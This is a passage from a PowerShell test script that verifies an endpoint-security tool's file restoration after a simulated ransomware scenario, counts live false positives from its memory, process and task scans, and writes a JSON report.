foreach ($kv in $hLive.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $ok3++ } else { $fail3 += [IO.Path]::GetFileName($kv.Key) } }
$report.tier4c_ransomware_structural += [ordered]@{
    scenario = 'w5_rw_03_live_created_no_restart'; total = $hLive.Count; restored = $ok3; alerts_delta = ($rwA3 - $rwB3); offender_frozen = $fz3; failed = $fail3
}

# ============================================================================
# TIER 6C: Live Whole-OS False-Positive Sweep (`memscan`, `ps`, `tasks`)
# ============================================================================
$memAll = @(& $RubberExe memscan --json 2>$null)
$psAll = @(& $RubberExe ps --json 2>$null)
$tasksAll = @(& $RubberExe tasks --json 2>$null)
$report.tier6c_live_os_fps = [ordered]@{
    live_memscan_fps = $memAll.Count
    live_ps_fps = $psAll.Count
    live_tasks_fps = $tasksAll.Count
    memscan_samples = @($memAll | Select-Object -First 3)
    ps_samples = @($psAll | Select-Object -First 3)
    tasks_samples = @($tasksAll | Select-Object -First 3)
}

$report | ConvertTo-Json -Depth 6 | Set-Content -Path $ReportPath -Encoding UTF8
Write-Output "WAVE5_REPORT_WRITTEN=$ReportPath"
